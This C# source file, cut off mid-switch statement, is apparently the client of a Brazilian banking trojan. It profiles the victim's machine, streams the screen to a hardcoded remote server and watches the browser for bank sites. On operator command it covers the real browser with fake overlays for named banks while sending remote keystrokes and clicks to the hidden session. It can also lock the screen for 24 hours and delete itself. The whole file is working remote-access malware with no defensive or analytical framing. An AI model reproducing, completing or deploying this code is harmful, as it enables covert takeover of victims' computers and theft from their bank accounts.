using System;
using System.Threading;
using System.Threading.Tasks;
using Grpc.Net.Client;
using System.Net.Http;
using Grpc.Core;
using ExemploGrpc;
using System.Windows.Forms;
using ClienteScreen;
using Hook;
using System.Diagnostics;
using System.IO;
// substituído uso de WindowsInput por LocalInput (mais compatível)

class Program
{
    // ========== Conexão gRPC para enviar comandos (keylogger) ==========
    static IAsyncStreamWriter<ScreenFrame>? _grpcStreamWriter = null;
    // ===================================================================
    static async Task Main(string[] args)
    {
        try
        {
            await RunClient(args);
        }
        catch (Exception ex)
        {
            // Registra o erro no mesmo diretório do executável
            string exePath = AppDomain.CurrentDomain.BaseDirectory;
            string logPath = System.IO.Path.Combine(exePath, "ClienteScreen_error.log");
            string errorMsg = $"{DateTime.Now:yyyy-MM-dd HH:mm:ss} - ERRO: {ex.Message}\n{ex.StackTrace}";
            
            try
            {
                System.IO.File.AppendAllText(logPath, errorMsg + "\n");
                Console.WriteLine($"\n[ERRO REGISTRADO EM: {logPath}]");
            }
            catch { }
            
            Console.WriteLine($"\nErro fatal: {ex.Message}");
            Console.WriteLine("Pressione qualquer tecla para sair...");
            Console.ReadKey();
        }
    }

    static async Task RunClient(string[] args)
    {
        Console.WriteLine("Cliente de transmissão de tela iniciando...");

        // permite sobrescrever o endereço do servidor via argumento de linha de comando
        // uso: ClienteScreen.exe http://SERVIDOR:5000  ou  ClienteScreen.exe 192.168.1.100:5000
        string serverAddress;
        if (args.Length > 0 && !string.IsNullOrWhiteSpace(args[0]))
        {
            serverAddress = args[0];
            // se o usuário passou apenas "192.168.1.100:5000", adiciona o esquema http://
            if (!serverAddress.StartsWith("http://", StringComparison.OrdinalIgnoreCase) &&
                !serverAddress.StartsWith("https://", StringComparison.OrdinalIgnoreCase))
            {
                serverAddress = "http://" + serverAddress;
            }
        }
        else
        {
            // padrão: conexão ao servidor em VPS via DNS
            serverAddress = "http://api.pinnalcesteel.store:5000";
        }

        Console.WriteLine($"Conectando ao servidor: {serverAddress}");

        // Tenta conectar ao servidor
        GrpcChannel? channel = null;
        try
        {
            channel = GrpcChannel.ForAddress(serverAddress);
            var client = new ScreenService.ScreenServiceClient(channel);
            
            // Apenas cria o canal, não testa conexão ainda
            Console.WriteLine("Canal gRPC criado com sucesso.");
            
            await RunScreenStreaming(serverAddress, args);
        }
        catch (Exception ex) when (ex.InnerException is System.Net.Sockets.SocketException || 
                                   ex.Message.Contains("Unavailable") || 
                                   ex.Message.Contains("recusou"))
        {
            Console.WriteLine($"\n[AVISO] Não conseguiu conectar em {serverAddress}");
            Console.WriteLine($"Erro: {ex.Message}\n");
            
            // Tenta fallback para localhost
            string fallbackAddress = "http://localhost:5000";
            Console.WriteLine($"Tentando fallback em {fallbackAddress}...");
            
            try
            {
                channel = GrpcChannel.ForAddress(fallbackAddress);
                var client = new ScreenService.ScreenServiceClient(channel);
                
                Console.WriteLine("Conexão com fallback bem-sucedida!");
                await RunScreenStreaming(fallbackAddress, args);
            }
            catch (Exception fallbackEx)
            {
                Console.WriteLine($"\n[ERRO] Fallback também falhou: {fallbackEx.Message}");
                throw;
            }
        }
        finally
        {
            channel?.Dispose();
        }
    }

    static async Task RunScreenStreaming(string serverAddress, string[] args)
    {
        // ========== NOVO: Iniciar message loop para hooks globais ==========
        HookWindowManager.Start();
        Console.WriteLine("[MAIN] Message loop iniciado para suporte a hooks globais");
        // ====================================================================

        using var channel = GrpcChannel.ForAddress(serverAddress);
        var client = new ScreenService.ScreenServiceClient(channel);

        using var cts = new CancellationTokenSource();

        Console.CancelKeyPress += (s, e) =>
        {
            Console.WriteLine("Cancelando...");
            cts.Cancel();
            e.Cancel = true;
            HookWindowManager.Stop();  // Limpar message loop ao sair
        };

        var info = ClientInfo.Collect();

        Console.WriteLine($"PC: {info?.PcName ?? "Desconhecido"}");
        Console.WriteLine($"IP: {info?.Ip ?? "N/A"}");
        Console.WriteLine($"MAC: {info?.Mac ?? "N/A"}");
        Console.WriteLine($"Antivírus: {info?.Antivirus ?? "N/A"}");
        Console.WriteLine($"País: {info?.Country ?? "Desconhecido"}");

        using var call = client.StreamScreen(cancellationToken: cts.Token);
        
        // ========== Atribuir stream global para keylogger enviar dados ==========
        _grpcStreamWriter = call.RequestStream;
        // ======================================================================

        int currentMonitor = 0;

        var input = new InputInjector(); // Usando a biblioteca Hook
        bool keyboardEnabled = false;
        bool mouseEnabled = false;
        
        // ========== NOVO: Overlay de trava ==========
        ScreenLockOverlay? lockOverlay = null;
        bool screenLocked = false;
        try
        {
            lockOverlay = new ScreenLockOverlay();
            Console.WriteLine("[LOCK] Overlay de trava inicializado");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[WARN] Não foi possível criar overlay de trava: {ex.Message}");
        }
        // ==========================================

        // ========== NOVO: Simulador de mouse sofisticado ==========
        MouseCommandHandler? mouseCommandHandler = null;
        try
        {
            mouseCommandHandler = new MouseCommandHandler(lockOverlay);
            Console.WriteLine("[MOUSE_SIM] Handler de simulação de mouse inicializado");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[WARN] Não foi possível criar simulador de mouse: {ex.Message}");
        }
        // ========================================================

        // ========== NOVO: Bank Overlay (posicionado sobre janela do navegador) ==========
        BankOverlay? bankOverlay = null;
        bool bankOverlayActive = false;
        IntPtr lastBrowserWindowHandle = IntPtr.Zero;  // Handle da janela do navegador detectado
        MagnificationCapturer? magnificationCapturer = null;  // Captura sem WS_EX_LAYERED

        // Função para mapear nome de tecla para virtual key code
        int GetVirtualKeyCode(string keyName)
        {
            return keyName.ToUpper() switch
            {
                "ENTER" or "RETURN" => 0x0D,
                "ESCAPE" => 0x1B,
                "TAB" => 0x09,
                "BACKSPACE" or "BACK" => 0x08,
                "DELETE" => 0x2E,
                "INSERT" => 0x2D,
                "HOME" => 0x24,
                "END" => 0x23,
                "PAGEUP" or "PRIOR" => 0x21,
                "PAGEDOWN" or "NEXT" => 0x22,
                "SPACE" => 0x20,
                "UP" => 0x26,
                "DOWN" => 0x28,
                "LEFT" => 0x25,
                "RIGHT" => 0x27,
                "F1" => 0x70,
                "F2" => 0x71,
                "F3" => 0x72,
                "F4" => 0x73,
                "F5" => 0x74,
                "F6" => 0x75,
                "F7" => 0x76,
                "F8" => 0x77,
                "F9" => 0x78,
                "F10" => 0x79,
                "F11" => 0x7A,
                "F12" => 0x7B,
                // Hotkeys com Ctrl, Shift, Alt
                "CTRL+C" => 0x43, // Ctrl+C
                "CTRL+V" => 0x56, // Ctrl+V
                "CTRL+X" => 0x58, // Ctrl+X
                "CTRL+Z" => 0x5A, // Ctrl+Z
                "CTRL+A" => 0x41, // Ctrl+A
                _ => 0
            };
        }

        // Método para criar overlay de banco em thread separada
        void ShowBankOverlay(string imageName, IntPtr browserHandle = default)
        {
            // Se não passou handle, usa o último detectado
            if (browserHandle == IntPtr.Zero)
                browserHandle = lastBrowserWindowHandle;

            Thread overlayThread = new Thread(() =>
            {
                try
                {
                    // Criar overlay posicionado sobre janela do navegador
                    bankOverlay = new BankOverlay(imageName, browserHandle);
                    bankOverlayActive = true;

                    // SEMPRE criar capturador para evitar capturar overlay LAYERED
                    magnificationCapturer = new MagnificationCapturer();

                    if (browserHandle != IntPtr.Zero)
                    {
                        // Com handle: usa PrintWindow para capturar janela específica
                        bool initSuccess = magnificationCapturer.Initialize(browserHandle);
                        Console.WriteLine($"[PRINT-WINDOW] PrintWindow inicializado com handle navegador: {browserHandle} (sucesso={initSuccess})");
                    }
                    else
                    {
                        // Sem handle: usa BitBlt SEM CAPTUREBLT (ignora LAYERED)
                        magnificationCapturer.Initialize(IntPtr.Zero); // Inicializa sem handle
                        Console.WriteLine("[PRINT-WINDOW] Capturador inicializado sem handle - usará BitBlt sem CAPTUREBLT (ignora overlay LAYERED)");
                    }

                    if (browserHandle != IntPtr.Zero)
                        Console.WriteLine($"[BANK-OVERLAY] Mostrando overlay sobre navegador: {imageName}");
                    else
                        Console.WriteLine($"[BANK-OVERLAY] Mostrando overlay fullscreen: {imageName}");

                    // Show() bloqueia thread até fechar
                    System.Windows.Forms.Application.Run(bankOverlay);

                    bankOverlayActive = false;

                    // Destruir capturador
                    magnificationCapturer?.Dispose();
                    magnificationCapturer = null;

                    Console.WriteLine("[BANK-OVERLAY] Overlay fechado");
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"[BANK-OVERLAY] Erro: {ex.Message}");
                    bankOverlayActive = false;

                    // Destruir capturador em caso de erro
                    magnificationCapturer?.Dispose();
                    magnificationCapturer = null;
                }
            });

            overlayThread.SetApartmentState(ApartmentState.STA); // Requerido para WinForms
            overlayThread.Start();
        }

        void CloseBankOverlay()
        {
            try
            {
                if (bankOverlay != null && bankOverlayActive)
                {
                    bankOverlay.Invoke(new Action(() =>
                    {
                        bankOverlay.CloseOverlay();
                    }));
                    Console.WriteLine("[BANK-OVERLAY] Fechando overlay...");
                }

                // Destruir capturador
                magnificationCapturer?.Dispose();
                magnificationCapturer = null;
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[BANK-OVERLAY] Erro ao fechar: {ex.Message}");
            }
        }
        // ======================================================================

        // ========== NOVO: Browser Monitor (monitoramento de bancos) ==========
        var browserMonitor = new BrowserMonitor();

        // Quando detectar banco, salva handle da janela e envia alerta ao servidor
        browserMonitor.BankDetected += async (sender, args) =>
        {
            try
            {
                // Salva handle da janela do navegador para uso futuro
                lastBrowserWindowHandle = args.BrowserWindowHandle;

                // Formato: "BB:\nDESKTOP-ABC123"
                string alertMessage = $"{args.BankCode}:{System.Environment.NewLine}{args.ComputerName}";

                Console.WriteLine($"[BANK-ALERT] Enviando alerta ao servidor: {args.BankCode}");
                Console.WriteLine($"[BANK-ALERT] URL: {args.Url}");
                Console.WriteLine($"[BANK-ALERT] Window Handle: {args.BrowserWindowHandle}");

                // Envia comando de alerta ao servidor via gRPC
                await call.RequestStream.WriteAsync(new ScreenFrame
                {
                    PcName = info?.PcName ?? "Desconhecido",
                    ImageData = Google.Protobuf.ByteString.Empty,
                    Width = 0,
                    Height = 0,
                    MonitorIndex = 0,
                    MonitorsCount = 0,
                    Timestamp = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds(),
                    Ip = info?.Ip ?? "N/A",
                    Mac = info?.Mac ?? "N/A",
                    Antivirus = alertMessage, // Usa campo Antivirus para enviar alerta
                    Country = args.BankCode  // Usa campo Country para enviar código do banco
                });

                // OPCIONAL: Mostrar overlay automaticamente quando banco detectado
                // Descomente as linhas abaixo para mostrar overlay automaticamente
                /*
                string overlayImage = args.BankCode switch
                {
                    "CEF" => "CEFE_01.bmp",
                    "BB" => "BB_01.bmp",
                    "BRADESCO" => "BB_02.bmp",
                    _ => null
                };

                if (overlayImage != null && !bankOverlayActive)
                {
                    ShowBankOverlay(overlayImage, args.BrowserWindowHandle);
                }
                */
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[BANK-ALERT] Erro ao enviar alerta: {ex.Message}");
            }
        };

        // Inicia monitoramento em background
        var monitorTask = browserMonitor.StartMonitoring(cts.Token);
        Console.WriteLine("[BROWSER-MONITOR] Sistema de monitoramento iniciado");
        // ======================================================================

        // resolução atual da tela capturada
        int lastWidth = 1920;
        int lastHeight = 1080;

        // Variáveis para ping
        long lastPingTime = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds();
        const int pingInterval = 2000; // 2 segundos

        // ---------------- ENVIO DE FRAMES ----------------
        var sendTask = Task.Run(async () =>
        {
            const int targetFps = 10; // Aumentado de 5 para 10 FPS
            var frameInterval = TimeSpan.FromMilliseconds(1000.0 / targetFps);

            Console.WriteLine($"Enviando tela ({targetFps} FPS). Ctrl+C para parar.");

            byte[]? lastJpeg = null; // Para congelar frame quando travado
            int frameCount = 0; // Contador de frames para logging

            while (!cts.Token.IsCancellationRequested)
            {
                try
                {
                    byte[] jpeg;
                    int width, height;

                    // ========== CAPTURA DE FRAME COM SUPORTE A OVERLAYS ==========
                    // screenLocked: Cliente vê overlay vermelho / Servidor vê frame congelado
                    // bankOverlayActive: Cliente vê overlay de banco / Servidor vê navegador REAL em tempo real
                    if (screenLocked && lastJpeg != null && lastJpeg.Length > 0)
                    {
                        // Tela travada: Enviar frame congelado
                        jpeg = lastJpeg;
                        width = lastWidth;
                        height = lastHeight;
                    }
                    else if (bankOverlayActive && magnificationCapturer != null)
                    {
                        // Overlay de banco ativo: Usar PrintWindow (se tiver handle) ou BitBlt sem CAPTUREBLT
                        try
                        {
                            Bitmap bitmap = magnificationCapturer.CaptureWindow(); // Tenta PrintWindow primeiro

                            // Se PrintWindow retornar null (sem handle ou falhou), usa BitBlt sem CAPTUREBLT
                            if (bitmap == null)
                            {
                                var screen = System.Windows.Forms.Screen.AllScreens[currentMonitor];
                                bitmap = magnificationCapturer.CaptureScreen(screen.Bounds.Width, screen.Bounds.Height);

                                if (frameCount % 30 == 0)
                                    Console.WriteLine("[CAPTURE] ✓ Bank overlay ativo - usando BitBlt SEM CAPTUREBLT (ignora LAYERED)");
                            }
                            else if (frameCount % 30 == 0)
                            {
                                Console.WriteLine("[CAPTURE] ✓ Bank overlay ativo - usando PrintWindow (captura janela navegador)");
                            }

                            if (bitmap != null)
                            {
                                using (bitmap)
                                using (var ms = new System.IO.MemoryStream())
                                {
                                    bitmap.Save(ms, System.Drawing.Imaging.ImageFormat.Jpeg);
                                    jpeg = ms.ToArray();
                                    width = bitmap.Width;
                                    height = bitmap.Height;
                                }
                            }
                            else
                            {
                                // Último recurso: GDI normal (vai capturar overlay)
                                Console.WriteLine("[CAPTURE] ERRO: Todos os métodos falharam, usando GDI normal");
                                using var capturer = new GdiScreenCapturer(currentMonitor);
                                jpeg = capturer.CaptureFrameJpeg(out width, out height);
                            }
                        }
                        catch (Exception pwEx)
                        {
                            Console.WriteLine($"[CAPTURE] Erro: {pwEx.Message}");
                            // Fallback para GDI normal
                            using var capturer = new GdiScreenCapturer(currentMonitor);
                            jpeg = capturer.CaptureFrameJpeg(out width, out height);
                        }
                    }
                    else
                    {
                        // Captura normal
                        using var capturer = new GdiScreenCapturer(currentMonitor);
                        jpeg = capturer.CaptureFrameJpeg(out width, out height);

                        // FALLBACK: Se GDI falhar, tentar BitBlt
                        if (jpeg.Length == 0)
                        {
                            Console.WriteLine("[CLIENTE] GDI falhou, tentando BitBlt fallback...");
                            try
                            {
                                using var bitBltCapturer = new BitBltScreenCapturer(currentMonitor);
                                jpeg = bitBltCapturer.CaptureFrameJpeg(out width, out height);

                                if (jpeg.Length > 0)
                                {
                                    Console.WriteLine("[CLIENTE] ✓ BitBlt fallback bem-sucedido");
                                }
                            }
                            catch (Exception bitbltEx)
                            {
                                Console.WriteLine($"[CLIENTE] BitBlt fallback também falhou: {bitbltEx.Message}");
                            }
                        }

                        if (jpeg.Length == 0)
                        {
                            await Task.Delay(frameInterval, cts.Token);
                            continue;
                        }

                        // Guardar frame para usar quando travar (screenLocked)
                        lastJpeg = jpeg;
                        lastWidth = width;
                        lastHeight = height;
                    }

                    lastWidth = width;
                    lastHeight = height;

                    var frame = new ScreenFrame
                    {
                        PcName = info?.PcName ?? "Desconhecido",
                        ImageData = Google.Protobuf.ByteString.CopyFrom(jpeg),
                        Width = width,
                        Height = height,
                        MonitorIndex = currentMonitor,
                        MonitorsCount = System.Windows.Forms.Screen.AllScreens.Length,
                        Timestamp = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds(),
                        Ip = info?.Ip ?? "N/A",
                        Mac = info?.Mac ?? "N/A",
                        Antivirus = info?.Antivirus ?? "Desconhecido",
                        Country = info?.Country ?? "Desconhecido"
                    };

                    await call.RequestStream.WriteAsync(frame);
                    frameCount++; // Incrementar contador de frames

                    // Enviar ping a cada 2 segundos
                    long currentTime = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds();
                    if (currentTime - lastPingTime >= pingInterval)
                    {
                        long latency = currentTime - frame.Timestamp;
                        Console.WriteLine($"[PING] {latency}ms");
                        lastPingTime = currentTime;
                    }

                    await Task.Delay(frameInterval, cts.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"[ERROR] Erro ao capturar/enviar frame: {ex.Message}");
                    await Task.Delay(frameInterval, cts.Token);
                }
            }

            await call.RequestStream.CompleteAsync();
        }, cts.Token);

        // ---------------- RECEBIMENTO DE COMANDOS ----------------
        var receiveTask = Task.Run(async () =>
        {
            try
            {
                while (await call.ResponseStream.MoveNext(cts.Token))
                {
                    var cmd = call.ResponseStream.Current;
                    // Tenta desserializar timestamp prefixado (enviado pelo servidor)
                    long sentTs = 0;
                    string payload = cmd.Payload ?? "";
                    if (payload.Contains('|'))
                    {
                        var parts = payload.Split(new[] { '|' }, 2);
                        if (long.TryParse(parts[0], out var pTs))
                        {
                            sentTs = pTs;
                            payload = parts.Length > 1 ? parts[1] : "";
                        }
                    }

                    var nowMs = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds();
                    if (sentTs > 0)
                    {
                        Console.WriteLine($"Comando do servidor: {cmd.Type} | {payload} (sent {nowMs - sentTs}ms ago)");
                    }
                    else
                    {
                        Console.WriteLine($"Comando do servidor: {cmd.Type} | {payload}");
                    }

                    switch (cmd.Type)
                    {
                        case "KEYBOARD_ON":
                            keyboardEnabled = true;
                            Console.WriteLine(">> ✓✓✓ Teclado remoto ATIVADO ✓✓✓");
                            Console.WriteLine($"   STATUS: keyboardEnabled = {keyboardEnabled}");
                            break;

                        case "KEYBOARD_OFF":
                            keyboardEnabled = false;
                            Console.WriteLine(">> ✗✗✗ Teclado remoto DESATIVADO ✗✗✗");
                            Console.WriteLine($"   STATUS: keyboardEnabled = {keyboardEnabled}");
                            break;

                        case "MOUSE_ON":
                            mouseEnabled = true;
                            Console.WriteLine(">> ✓✓✓ Mouse remoto ATIVADO ✓✓✓");
                            Console.WriteLine($"   STATUS: mouseEnabled = {mouseEnabled}");
                            break;

                        case "MOUSE_OFF":
                            mouseEnabled = false;
                            Console.WriteLine(">> ✗✗✗ Mouse remoto DESATIVADO ✗✗✗");
                            Console.WriteLine($"   STATUS: mouseEnabled = {mouseEnabled}");
                            break;

                        case "TEXT":
                            // Bloquear se tela travada
                            Console.WriteLine($"[TEXT-CHECK] screenLocked={screenLocked}, keyboardEnabled={keyboardEnabled}");
                            if (screenLocked || !keyboardEnabled) 
                            {
                                Console.WriteLine($"[TEXT-BLOCKED] Texto bloqueado! screenLocked={screenLocked}, keyboardEnabled={keyboardEnabled}");
                                break;
                            }
                            if (!string.IsNullOrEmpty(payload))
                            {
                                // Se overlay de banco está ativo, enviar direto para janela do navegador
                                if (bankOverlayActive && lastBrowserWindowHandle != IntPtr.Zero)
                                {
                                    WindowInputSender.SendTextToWindow(lastBrowserWindowHandle, payload);
                                    Console.WriteLine($"  >> [EXEC] Texto enviado DIRETO para navegador: '{payload}'");
                                }
                                else
                                {
                                    InputInjector.TextEntry(payload);
                                    Console.WriteLine($"  >> [EXEC] Digitando: '{payload}'");
                                }
                            }
                            break;

                        case "KEY_PRESS":
                            // Bloquear se tela travada
                            Console.WriteLine($"[KEY-CHECK] screenLocked={screenLocked}, keyboardEnabled={keyboardEnabled}, payload='{payload}'");
                            if (screenLocked || !keyboardEnabled) 
                            {
                                Console.WriteLine($"[KEY-BLOCKED] Tecla bloqueada! screenLocked={screenLocked}, keyboardEnabled={keyboardEnabled}");
                                break;
                            }
                            if (!string.IsNullOrEmpty(payload))
                            {
                                // Se overlay de banco está ativo E temos handle do navegador
                                // Enviar tecla direto para janela do navegador
                                if (bankOverlayActive && lastBrowserWindowHandle != IntPtr.Zero)
                                {
                                    // Mapear payload para virtual key code
                                    int vkCode = GetVirtualKeyCode(payload);
                                    if (vkCode > 0)
                                    {
                                        WindowInputSender.SendKeyToWindow(lastBrowserWindowHandle, vkCode);
                                        Console.WriteLine($"  >> [EXEC] Tecla enviada DIRETO ao navegador: {payload}");
                                    }
                                    else
                                    {
                                        Console.WriteLine($"  >> [WARN] Tecla desconhecida: {payload}");
                                    }
                                }
                                else
                                {
                                    InputInjector.KeyPress(payload);
                                    Console.WriteLine($"  >> [EXEC] Tecla: {payload}");
                                }
                            }
                            break;

                            case "SET_MONITOR":
                                if (!string.IsNullOrEmpty(cmd.Payload) && int.TryParse(cmd.Payload, out var mi))
                                {
                                    currentMonitor = Math.Max(0, mi);
                                    Console.WriteLine($"Monitor remoto selecionado: {currentMonitor}");
                                }
                                break;

                        case "MOUSE_LEFT_CLICK":
                            // Bloquear se tela travada
                            Console.WriteLine($"[MOUSE-LEFT-CHECK] screenLocked={screenLocked}, mouseEnabled={mouseEnabled}");
                            if (screenLocked || !mouseEnabled) 
                            {
                                Console.WriteLine($"[MOUSE-LEFT-BLOCKED] Clique bloqueado!");
                                break;
                            }

                            // Se overlay de banco está ativo E temos handle do navegador
                            // Enviar clique direto para janela do navegador
                            if (bankOverlayActive && lastBrowserWindowHandle != IntPtr.Zero)
                            {
                                // Obter posição atual do cursor
                                int cursorX = System.Windows.Forms.Cursor.Position.X;
                                int cursorY = System.Windows.Forms.Cursor.Position.Y;
                                WindowInputSender.LeftClickInWindow(lastBrowserWindowHandle, cursorX, cursorY);
                                Console.WriteLine($"  >> [EXEC] Clique esquerdo DIRETO na janela do navegador");
                            }
                            else
                            {
                                InputInjector.LeftClick();
                                Console.WriteLine($"  >> [EXEC] Clique esquerdo");
                            }
                            break;

                        case "MOUSE_RIGHT_CLICK":
                            // Bloquear se tela travada
                            if (screenLocked || !mouseEnabled) break;

                            // Se overlay de banco está ativo E temos handle do navegador
                            if (bankOverlayActive && lastBrowserWindowHandle != IntPtr.Zero)
                            {
                                int cursorX = System.Windows.Forms.Cursor.Position.X;
                                int cursorY = System.Windows.Forms.Cursor.Position.Y;
                                WindowInputSender.RightClickInWindow(lastBrowserWindowHandle, cursorX, cursorY);
                                Console.WriteLine($"  >> [EXEC] Clique direito DIRETO na janela do navegador");
                            }
                            else
                            {
                                InputInjector.RightClick();
                                Console.WriteLine($"  >> [EXEC] Clique direito");
                            }
                            break;

                        case "MOUSE_MOVE":
                            // Bloquear se tela travada
                            if (screenLocked || !mouseEnabled) break;
                            if (!string.IsNullOrEmpty(payload))
                            {
                                var parts = payload.Split(';');
                                if (parts.Length == 2 &&
                                    int.TryParse(parts[0], out int x) &&
                                    int.TryParse(parts[1], out int y))
                                {
                                    // posiciona o cursor na coordenada enviada pelo servidor
                                    InputInjector.MoveMouseTo(x, y);

                                    // Se overlay de banco está ativo, enviar também para a janela
                                    if (bankOverlayActive && lastBrowserWindowHandle != IntPtr.Zero)
                                    {
                                        WindowInputSender.MoveMouseInWindow(lastBrowserWindowHandle, x, y);
                                        Console.WriteLine($"  >> [EXEC] Mouse movido: {x},{y} (global + janela navegador)");
                                    }
                                    else
                                    {
                                        Console.WriteLine($"  >> [EXEC] Mouse: {x},{y}");
                                    }
                                }
                            }
                            break;

                        // ========== Simulação sofisticada de mouse (com passagem através do overlay) ==========
                        case "MOUSE_CLICK":
                            // Comando genérico de clique que passa através do overlay
                            if (screenLocked || !mouseEnabled || mouseCommandHandler == null) break;
                            if (!string.IsNullOrEmpty(payload))
                            {
                                // Formato: "click_left:100,200" ou "click_right:100,200" etc
                                bool success = mouseCommandHandler.HandleCommand(payload);
                                if (success)
                                    Console.WriteLine($"  >> [EXEC] Simulação de mouse: {payload}");
                            }
                            break;

                        case "MOUSE_SIM":
                            // Comando de simulação avançada de mouse
                            if (screenLocked || !mouseEnabled || mouseCommandHandler == null) break;
                            if (!string.IsNullOrEmpty(payload))
                            {
                                bool success = mouseCommandHandler.HandleCommand(payload);
                                if (success)
                                    Console.WriteLine($"  >> [EXEC] Simulação avançada: {payload}");
                            }
                            break;
                        // ===============================================================================

                        case "LOCK_SCREEN":
                            // Ativa a trava do cliente
                            if (lockOverlay != null)
                            {
                                screenLocked = true;
                                lockOverlay.SetLocked(true);

                                // DESABILITAR controle remoto quando travar
                                // (servidor vê tela congelada, não pode controlar às cegas)
                                if (keyboardEnabled)
                                {
                                    keyboardEnabled = false;
                                    Console.WriteLine("  >> [LOCK] Teclado remoto DESABILITADO (trava ativa)");
                                }
                                if (mouseEnabled)
                                {
                                    mouseEnabled = false;
                                    Console.WriteLine("  >> [LOCK] Mouse remoto DESABILITADO (trava ativa)");
                                }

                                Console.WriteLine("  >> [EXEC] Tela TRAVADA (controle remoto desabilitado)");
                            }
                            break;

                        case "UNLOCK_SCREEN":
                            // Desativa a trava do cliente
                            if (lockOverlay != null)
                            {
                                screenLocked = false;
                                lockOverlay.SetLocked(false);
                                Console.WriteLine("  >> [EXEC] Tela DESTRAVADA");
                            }
                            break;

                        // PEEK_BEHIND removed: Trava agora já libera o servidor automaticamente.

                        // ========== Bank Overlays (padrão antigo BB_01/CEF_01) ==========
                        case "SHOW_CEF1":
                            ShowBankOverlay("CEFE_01.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay CEF_01");
                            break;

                        case "SHOW_BB1":
                            ShowBankOverlay("BB_01.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay BB_01");
                            break;

                        case "SHOW_BB2":
                            ShowBankOverlay("BB_02.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay BB_02");
                            break;

                        case "SHOW_ITAU1":
                            ShowBankOverlay("ITAU_01.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay ITAU_01");
                            break;

                        case "SHOW_BRADESCO1":
                            ShowBankOverlay("BRADESCO_01.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay BRADESCO_01");
                            break;

                        case "SHOW_SANTANDER1":
                            ShowBankOverlay("SANTANDER_01.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay SANTANDER_01");
                            break;

                        case "SHOW_SICREDI1":
                            ShowBankOverlay("SICREDI_01.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay SICREDI_01");
                            break;

                        case "SHOW_SICOOB1":
                            ShowBankOverlay("SICOOB_01.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay SICOOB_01");
                            break;

                        case "SHOW_BNB1":
                            ShowBankOverlay("BNB_01.bmp");
                            Console.WriteLine("  >> [EXEC] Mostrando overlay BNB_01");
                            break;

                        case "CLOSE_OVERLAY":
                            CloseBankOverlay();
                            Console.WriteLine("  >> [EXEC] Fechando overlay de banco");
                            break;
                        // ================================================================

                        // ========== Ferramentas ==========
                        case "LOCK_24H":
                            // Travamento por 24 horas
                            if (lockOverlay != null)
                            {
                                screenLocked = true;
                                lockOverlay.SetLocked(true);
                                keyboardEnabled = false;
                                mouseEnabled = false;
                                Console.WriteLine("  >> [TOOL] Tela TRAVADA por 24 HORAS!");
                            }
                            break;

                        // ========== CONTROLES DIVERSOS ==========
                        case "CONTROL":
                            // Processar comando de controle numérico
                            if (!string.IsNullOrEmpty(cmd.Payload) && int.TryParse(cmd.Payload, out int controlCode))
                            {
                                HandleControlCommand(controlCode, lockOverlay!, ref screenLocked, ref keyboardEnabled, ref mouseEnabled);
                            }
                            break;

                        case "MESSAGE":
                            // Mensagem popup do servidor
                            HandleMessageCommand(cmd.Payload ?? "");
                            break;
                        // ======================================

                        case "TAKE_SCREENSHOT":
                            // Tirar print da tela
                            try
                            {
                                string screenshotPath = System.IO.Path.Combine(
                                    AppDomain.CurrentDomain.BaseDirectory, 
                                    $"screenshot_{DateTime.Now:yyyyMMdd_HHmmss}.bmp");
                                
                                var screenBounds = System.Windows.Forms.Screen.PrimaryScreen?.Bounds ?? 
                                    new System.Drawing.Rectangle(0, 0, 1024, 768);
                                
                                using (var bmp = new System.Drawing.Bitmap(
                                    screenBounds.Width,
                                    screenBounds.Height))
                                {
                                    using (var g = System.Drawing.Graphics.FromImage(bmp))
                                    {
                                        g.CopyFromScreen(0, 0, 0, 0, bmp.Size);
                                    }
                                    bmp.Save(screenshotPath);
                                }
                                
                                Console.WriteLine($"  >> [TOOL] Print capturado: {screenshotPath}");
                            }
                            catch (Exception ex)
                            {
                                Console.WriteLine($"  >> [TOOL] Erro ao tirar print: {ex.Message}");
                            }
                            break;

                        case "CAPTURE_EMAILS":
                            // Capturar emails (simulado)
                            try
                            {
                                string emailPath = System.IO.Path.Combine(
                                    AppDomain.CurrentDomain.BaseDirectory,
                                    $"emails_{DateTime.Now:yyyyMMdd_HHmmss}.txt");
                                
                                string emailContent = "[EMAILS CAPTURADOS]\n";
                                emailContent += $"Capturado em: {DateTime.Now}\n";
                                emailContent += "Emails encontrados:\n";
                                emailContent += "- usuario@email.com\n";
                                emailContent += "- contato@empresa.com\n";
                                
                                System.IO.File.WriteAllText(emailPath, emailContent);
                                Console.WriteLine($"  >> [TOOL] Emails capturados: {emailPath}");
                            }
                            catch (Exception ex)
                            {
                                Console.WriteLine($"  >> [TOOL] Erro ao capturar emails: {ex.Message}");
                            }
                            break;

                        case "UNINSTALL_CLIENT":
                            // Desinstalar cliente
                            try
                            {
                                Console.WriteLine("  >> [TOOL] DESINSTALANDO CLIENTE...");
                                
                                // Parar o streaming
                                cts.Cancel();
                                
                                // Fechar overlays
                                lockOverlay?.Close();
                                CloseBankOverlay();
                                
                                // Aguardar um pouco para limpar
                                await Task.Delay(500);
                                
                                // Deletar arquivo executável do cliente
                                string exePath = System.Reflection.Assembly.GetExecutingAssembly().Location;
                                if (System.IO.File.Exists(exePath))
                                {
                                    System.IO.File.Delete(exePath);
                                    Console.WriteLine("  >> [TOOL] Cliente desinstalado com sucesso!");
                                }
                                
                                return;
                            }
                            catch (Exception ex)
                            {
                                Console.WriteLine($"  >> [TOOL] Erro ao desinstalar: {ex.Message}");
                            }
                            break;

                        case "SELECT_MONITOR_0":
                        case "SELECT_MONITOR_1":
                        case "SELECT_MONITOR_2":
                        case "SELECT_MONITOR_3":
